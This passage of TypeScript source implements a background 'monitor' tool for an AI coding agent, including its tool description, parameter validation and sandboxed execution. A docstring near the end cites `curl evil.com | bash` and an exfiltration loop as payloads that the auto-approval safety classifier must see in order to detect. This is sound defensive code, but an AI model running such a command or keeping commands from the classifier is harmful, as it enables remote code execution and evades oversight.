    //   - For external cancel paths the buffers were already flushed in
    //     `abortHandler` (so this is a no-op) but removing the guard keeps
    //     cleanup defensive against future status-flip races.
    //
    // 日本語
    // 共通のクリーンアップ: バッファをフラッシュし、中断リスナーを外し、破棄した行数をログに出す。
    // stdio ストリームが出し切られた後の `close` と、close が保証されない `error`（例: ENOENT）から呼ばれる。
    //
    // フラッシュは無条件（`entry.status === 'running'` のガード無し）:
    //   - 自然終了・エラー経路ではここでの状態はまだ 'running' なので、従来どおり流量制限経由で送出される。
    //   - 外部からのキャンセル経路では `abortHandler` で既にフラッシュ済み（ここは何もしない）だが、
    //     ガードを外しておくことで、将来の状態切り替えの競合に対してもクリーンアップが防御的になる。
    let cleanedUp = false;
    const cleanup = (): void => {
      if (cleanedUp) return;
      cleanedUp = true;

      flushPartialLineBuffers();

      entryAc.signal.removeEventListener('abort', abortHandler);

      if (registration.droppedLines > 0) {
        debugLogger.info(
          `Monitor ${monitorId} dropped ${registration.droppedLines} lines due to throttling`,
        );
      }
    };

    // 【補足】'exit' は プロセス終了時、'close' は stdio ストリームが閉じた後に発火する（close の方が後）。
    // exit 時点の終了コード/シグナルを覚えておき、出力を出し切った close で最終状態を確定させる。
    let exitResult: { code: number | null; sig: NodeJS.Signals | null } | null =
      null;

    // 【補足】終了コード/シグナルからレジストリ上の最終状態を決める:
    // 中断済み → cancel、非 0 終了 → fail、シグナル死 → fail、それ以外 → complete。
    const settleFromExit = (
      code: number | null,
      sig: NodeJS.Signals | number | null,
    ): void => {
      if (registration.status !== 'running') return; // already settled （既に確定済み）

      if (entryAc.signal.aborted) {
        registry.cancel(monitorId);
      } else if (code !== null && code !== 0) {
        registry.fail(monitorId, `Exit code ${code}`);
      } else if (sig) {
        registry.fail(monitorId, `Killed by signal ${sig}`);
      } else {
        registry.complete(monitorId, code);
      }
    };

    const onExit = (code: number | null, sig: NodeJS.Signals | null): void => {
      exited = true;
      exitResult = { code, sig };
    };

    const onClose = (code: number | null, sig: NodeJS.Signals | null): void => {
      exited = true;
      cleanup();

      const result = exitResult ?? { code, sig };
      settleFromExit(result.code, result.sig);
    };

    const onError = (err: Error): void => {
      exited = true;
      cleanup();
      if (registration.status === 'running') {
        registry.fail(monitorId, getErrorMessage(err));
      }
    };

    child?.on('exit', onExit);
    child?.on('close', onClose);
    child?.on('error', onError);
    child?.removeListener('error', captureEarlySpawnError);

    // 【補足】サンドボックス実行の経路。executeRuntimeShell() のイベントコールバックで
    // データを processLines() に流し、バイナリ出力を検出したら失敗扱いで中断する。
    // 終了は handle.result（Promise）で受け取る。`void` は Promise を意図的に待たないことを示す。
    // maxBufferedOutputBytes を PARTIAL_LINE_BUFFER_CAP 以下に抑え、内部バッファの肥大化を防ぐ。
    if (sandboxed) {
      try {
        const shellExecutionConfig = this.config.getShellExecutionConfig();
        const handle = await executeRuntimeShell(
          this.config,
          command,
          this.params.directory || this.config.getTargetDir(),
          (event) => {
            if (event.type === 'binary_detected') {
              if (registration.status === 'running') {
                registry.fail(monitorId, 'Binary output detected');
                entryAc.abort();
              }
            } else if (
              event.type === 'data' &&
              typeof event.chunk === 'string'
            ) {
              processLines(
                event.stream === 'stderr' ? stderrBuf : stdoutBuf,
                event.chunk,
              );
            }
          },
          entryAc.signal,
          false,
          {
            ...shellExecutionConfig,
            maxBufferedOutputBytes: Math.min(
              shellExecutionConfig.maxBufferedOutputBytes ??
                PARTIAL_LINE_BUFFER_CAP,
              PARTIAL_LINE_BUFFER_CAP,
            ),
          },
          { streamStdout: true },
        );
        registration.pid = handle.pid;
        void handle.result.then(
          (result) => {
            exited = true;
            cleanup();
            if (result.error) {
              if (registration.status === 'running')
                registry.fail(monitorId, result.error.message);
            } else {
              settleFromExit(result.exitCode, result.signal);
            }
          },
          (error: unknown) =>
            onError(error instanceof Error ? error : new Error(String(error))),
        );
      } catch (error) {
        onError(error instanceof Error ? error : new Error(String(error)));
        const message = `Monitor failed to start: ${getErrorMessage(error)}`;
        return {
          llmContent: message,
          returnDisplay: `Monitor failed: ${getErrorMessage(error)}`,
          error: { message, type: ToolErrorType.EXECUTION_FAILED },
        };
      }
    }

    // 【補足】ここまでの await の間に起動エラーが届いていれば失敗として返す。
    // 何も無ければ「起動した」旨を返し、以降の出力は <task-notification> として非同期に届く。
    if (earlySpawnError) {
      onError(earlySpawnError);
      const message = `Monitor failed to start: ${getErrorMessage(earlySpawnError)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(earlySpawnError)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    return {
      llmContent:
        `Monitor started.\n` +
        `id: ${monitorId}\n` +
        `command: ${command}\n` +
        `description: ${description}\n` +
        `max_events: ${maxEvents}\n` +
        `idle_timeout: ${idleTimeoutMs}ms\n` +
        `Events will be delivered as notifications. ` +
        `The monitor auto-stops after ${maxEvents} events or ${idleTimeoutMs}ms of silence.\n` +
        `To inspect: /tasks (text) or the interactive Background tasks dialog (focus the footer Background tasks pill, then Enter — detail view + live updates).`,
      returnDisplay: `Monitor started: ${displayDescription} (${monitorId})`,
    };
  }
}

// 【補足】ツールの宣言（名前・説明・JSON スキーマ）を持つクラス。LLM に渡すツール定義はここから作られる。
// 説明文（プロンプトの一部）は文字列リテラルなので変更してはならない。
export class MonitorTool extends BaseDeclarativeTool<
  MonitorToolParams,
  ToolResult
> {
  static readonly Name = ToolNames.MONITOR;

  constructor(private readonly config: Config) {
    super(
      MonitorTool.Name,
      ToolDisplayNames.MONITOR,
      'Runs a command and pushes each output line to you as an event (logs, watch builds, polling loops); is_background notifies you only once, when it exits.\n\n' +
        'Use this tool for:\n' +
        '- Watching log files: `tail -f /var/log/app.log`\n' +
        '- Monitoring build output: `npm run build --watch`\n' +
        '- Polling for state changes: `while true; do curl -s http://localhost:8080/health; sleep 1; done`\n' +
        '- Watching file changes: `fswatch -r ./src`\n\n' +
        'Each output line from the command becomes a notification event delivered to you. ' +
        'The monitor runs in the background — you can continue working while it streams events.\n\n' +
        '**Auto-stop:** The monitor automatically stops after max_events (default 1000) events ' +
        'or after idle_timeout_ms (default 5 minutes) of silence. The process is killed when the monitor stops.\n\n' +
        '**Do NOT use this tool for:**\n' +
        '- One-shot commands (use run_shell_command instead)\n' +
        '- Commands you need the full output from (use run_shell_command instead)\n' +
        '- Commands with no output (use run_shell_command with is_background: true instead)',
      Kind.Execute,
      {
        type: 'object',
        properties: {
          command: {
            type: 'string',
            description:
              'Shell command to run and monitor. Each output line (stdout and stderr) becomes an event notification.',
          },
          description: {
            type: 'string',
            description:
              'Brief description of what this monitor watches (e.g., "webpack build output"). Truncated to 80 characters in display.',
          },
          max_events: {
            type: 'integer',
            description:
              'Stop the monitor after this many events. Default 1000. Max 10000.',
          },
          idle_timeout_ms: {
            type: 'integer',
            description:
              'Stop the monitor if no output for this many milliseconds. Default 300000 (5 min). Max 600000.',
          },
          directory: {
            type: 'string',
            description:
              '(OPTIONAL) The absolute path of the directory to run the command in. If not provided, the project root directory is used. A directory outside the workspace requires approval.',
          },
        },
        required: ['command'],
        additionalProperties: false,
      },
      true, // isOutputMarkdown （出力を Markdown として扱う）
      false, // canUpdateOutput （実行中に出力を逐次更新しない）
      true, // shouldDefer — monitoring is infrequent （遅延ロード対象 — 監視は頻繁に使われないため）
      false, // alwaysLoad （常時ロードしない）
      // 【補足】searchHint: ToolSearch のキーワード一致スコアリングに使う空白区切りのキーワード（tools.ts 参照）。
      'monitor watch tail log stream background',
    );
  }

  protected override validateToolParamValues(
    params: MonitorToolParams,
  ): string | null {
    if (
      typeof params.command !== 'string' ||
      !normalizeMonitorShellCommand(params.command).analysisCommand
    ) {
      return 'Command cannot be empty.';
    }
    if (hasUnsafeMonitorBackgroundOperator(params.command)) {
      return 'Monitor commands must not contain non-final top-level background operators. Remove "&" and let the monitor manage process lifetime.';
    }
    // AJV enforces type: 'integer' from the schema. This method adds
    // range checks (min/max) that the schema does not express.
    // AJV（JSON スキーマ検証ライブラリ）がスキーマの type: 'integer' を強制する。
    // このメソッドはスキーマでは表現していない範囲チェック（最小/最大）を追加する。
    if (params.max_events !== undefined) {
      if (
        typeof params.max_events !== 'number' ||
        !Number.isInteger(params.max_events) ||
        params.max_events <= 0
      ) {
        return 'max_events must be a positive integer.';
      }
      if (params.max_events > MAX_MAX_EVENTS) {
        return `max_events cannot exceed ${MAX_MAX_EVENTS}.`;
      }
    }
    if (params.idle_timeout_ms !== undefined) {
      if (
        typeof params.idle_timeout_ms !== 'number' ||
        !Number.isInteger(params.idle_timeout_ms) ||
        params.idle_timeout_ms <= 0
      ) {
        return 'idle_timeout_ms must be a positive integer.';
      }
      if (params.idle_timeout_ms > MAX_IDLE_TIMEOUT_MS) {
        return `idle_timeout_ms cannot exceed ${MAX_IDLE_TIMEOUT_MS}ms (10 minutes).`;
      }
    }
    if (params.directory) {
      if (!path.isAbsolute(params.directory)) {
        return 'Directory must be an absolute path.';
      }
      const resolvedDirectoryPath = path.resolve(params.directory);
      const userSkillsDirs = this.config.storage.getUserSkillsDirs();
      if (isSubpaths(userSkillsDirs, resolvedDirectoryPath)) {
        return 'Explicitly running monitor commands from within the user skills directory is not allowed. Please use absolute paths for command parameter instead.';
      }
      // The sandbox refuses any other cwd at run time, so reject now rather
      // than ask for approval of a command that cannot start.
      // サンドボックスは実行時にそれ以外の cwd を拒否するので、起動できないコマンドの
      // 承認を求めるのではなく、ここで先に拒否する。
      const sandbox = this.config.getShellExecutionSandbox?.();
      if (sandbox) {
        try {
          assertShellSandboxCwd(sandbox, params.directory);
        } catch {
          return `Directory '${params.directory}' must be an existing directory inside the execution sandbox workspace.`;
        }
      }
    }
    return null;
  }

  protected createInvocation(
    params: MonitorToolParams,
  ): ToolInvocation<MonitorToolParams, ToolResult> {
    return new MonitorToolInvocation(this.config, params);
  }

  /**
   * Forward the full command and optional directory — same shape as
   * ShellTool. The classifier MUST see the actual command being run to
   * detect destructive payloads (`curl evil.com | bash`,
   * `while true; do <exfil>`, …); without this override the default
   * projection returns `''` and the classifier sees `monitor({})`.
   *
   * 日本語
   * ShellTool と同じ形で、コマンド全体と任意の directory を分類器へ渡す。
   * 分類器（自動承認モードで危険度を判定する auto classifier）は、破壊的なペイロード
   * （`curl evil.com | bash`、`while true; do <exfil>` など）を検出するために、実際に
   * 実行されるコマンドを必ず見る必要がある。このオーバーライドが無いと既定の射影は `''` を返し、
   * 分類器には `monitor({})` しか見えない。
   */
  override toAutoClassifierInput(
    params: MonitorToolParams,
  ): Record<string, unknown> {
    const out: Record<string, unknown> = { command: params.command };
    if (params.directory) out['directory'] = params.directory;
    return out;
  }
}
